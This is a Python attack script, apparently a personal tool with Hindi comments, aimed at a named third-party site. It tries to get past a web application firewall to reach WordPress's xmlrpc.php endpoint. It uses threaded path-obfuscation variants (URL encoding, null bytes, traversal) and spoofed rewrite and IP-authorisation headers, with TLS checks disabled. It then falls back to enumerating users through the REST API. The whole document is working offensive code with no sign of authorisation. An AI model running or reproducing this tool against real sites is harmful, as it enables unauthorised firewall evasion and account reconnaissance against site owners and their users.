import requests
import random
import concurrent.futures
from colorama import Fore, Style, init
from urllib3.exceptions import InsecureRequestWarning

# --- SETUP ---
init(autoreset=True)
requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)

# --- TARGET CONFIGURATION (UPDATED) ---
# Maine yaha link sahi kar diya hai
BASE_URL = "https://everphone.com" 
THREADS = 10

# 1. Path Obfuscation List (Firewall confuse karne ke liye)
BYPASS_PATHS = [
    "/xmlrpc.php",
    "/xmlrpc.php/",
    "/./xmlrpc.php",             
    "//xmlrpc.php",              
    "/xmlrpc.php?test=1",        
    "/xmlrpc.php%00",            
    "/%78mlrpc.php",             
    "/%78%6d%6c%72%70%63.php",   
    "/wp-login.php/../../xmlrpc.php", 
    "/xmlrpc.php;.css",          
    "/XMLRPC.php",               
    "/xmlrpc.php%20",            
    "/index.php/xmlrpc.php"      
]

# 2. Header Overriding (X-Rewrite)
REWRITE_HEADERS = [
    {"X-Original-URL": "/xmlrpc.php"},
    {"X-Rewrite-URL": "/xmlrpc.php"},
    {"X-Forwarded-URL": "/xmlrpc.php"},
    {"X-Custom-IP-Authorization": "127.0.0.1"}
]

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36"
]

def get_headers(extra={}):
    h = {
        "User-Agent": random.choice(USER_AGENTS),
        "Content-Type": "application/xml",
        "Accept": "*/*"
    }
    h.update(extra)
    return h

def test_bypass(path_variant, specific_header=None):
    """
    Tries to hit the XMLRPC endpoint using various disguises.
    """
    # Fix URL construction
    if path_variant:
        target = f"{BASE_URL}{path_variant}"
    else:
        target = f"{BASE_URL}/"

    payload = """
    <methodCall>
      <methodName>system.listMethods</methodName>
      <params></params>
    </methodCall>
    """
    
    try:
        if specific_header:
            # Header Overriding Attack
            resp = requests.post(target, data=payload, headers=get_headers(specific_header), verify=False, timeout=8)
            desc = f"Header Bypass: {list(specific_header.keys())[0]}"
        else:
            # Path Obfuscation Attack
            resp = requests.post(target, data=payload, headers=get_headers(), verify=False, timeout=8)
            desc = f"Path Mutation: {path_variant}"

        # --- ANALYSIS ---
        if resp.status_code == 200 and ("methodResponse" in resp.text or "faultCode" in resp.text):
            return True, Fore.GREEN + Style.BRIGHT + f"[+] BYPASS SUCCESSFUL! -> {desc}", resp.status_code
            
        elif resp.status_code == 405:
            return False, Fore.BLUE + f"[?] Interesting (File Exists): {desc} [Status: 405]", resp.status_code
            
        elif resp.status_code not in [403, 404]:
             return False, Fore.YELLOW + f"[!] Anomaly: {desc} [Status: {resp.status_code}]", resp.status_code
             
        return False, None, resp.status_code

    except Exception as e:
        return False, None, 0

def start_bypass_engine():
    print(Fore.CYAN + Style.BRIGHT + f"""
    =======================================================
       QUANTUM BYPASS ENGINE (Hypersonic & Stealth)
       Targeting: {BASE_URL}/xmlrpc.php via WAF Evasion
    =======================================================
    """)

    tasks = []
    
    # Queue Path Variations
    for path in BYPASS_PATHS:
        tasks.append((path, None))
        
    # Queue Header Overrides
    for header in REWRITE_HEADERS:
        tasks.append((None, header))

    print(Fore.YELLOW + f"[*] Launching {len(tasks)} bypass vectors with {THREADS} threads...")
    
    bypass_found = False
    
    with concurrent.futures.ThreadPoolExecutor(max_workers=THREADS) as executor:
        future_to_scan = {executor.submit(test_bypass, t[0], t[1]): t for t in tasks}
        
        for future in concurrent.futures.as_completed(future_to_scan):
            success, msg, code = future.result()
            
            if msg:
                print(msg)
                if success:
                    bypass_found = True
    
    if bypass_found:
        print(Fore.GREEN + "\n[!!!] HOST IS VULNERABLE via Bypass Technique!")
    else:
        print(Fore.RED + "\n[-] All bypass attempts failed. WAF rules are very strict.")
        
        # --- PLAN B: REST API CHECK ---
        print(Fore.CYAN + "\n[*] Attempting PLAN B: Checking REST API (Alternative User Enumeration)...")
        try:
            api_url = f"{BASE_URL}/wp-json/wp/v2/users"
            r = requests.get(api_url, verify=False, timeout=10)
            if r.status_code == 200:
                print(Fore.GREEN + f"[+] SUCCESS: REST API is Open! ({api_url})")
                print(Fore.WHITE + "    You can list users via JSON without XML-RPC.")
            else:
                print(Fore.RED + f"[-] REST API also blocked/hidden. Status: {r.status_code}")
        except Exception as e:
            print(Fore.RED + f"[-] REST API Check Failed: {e}")

if __name__ == "__main__":
    start_bypass_engine()
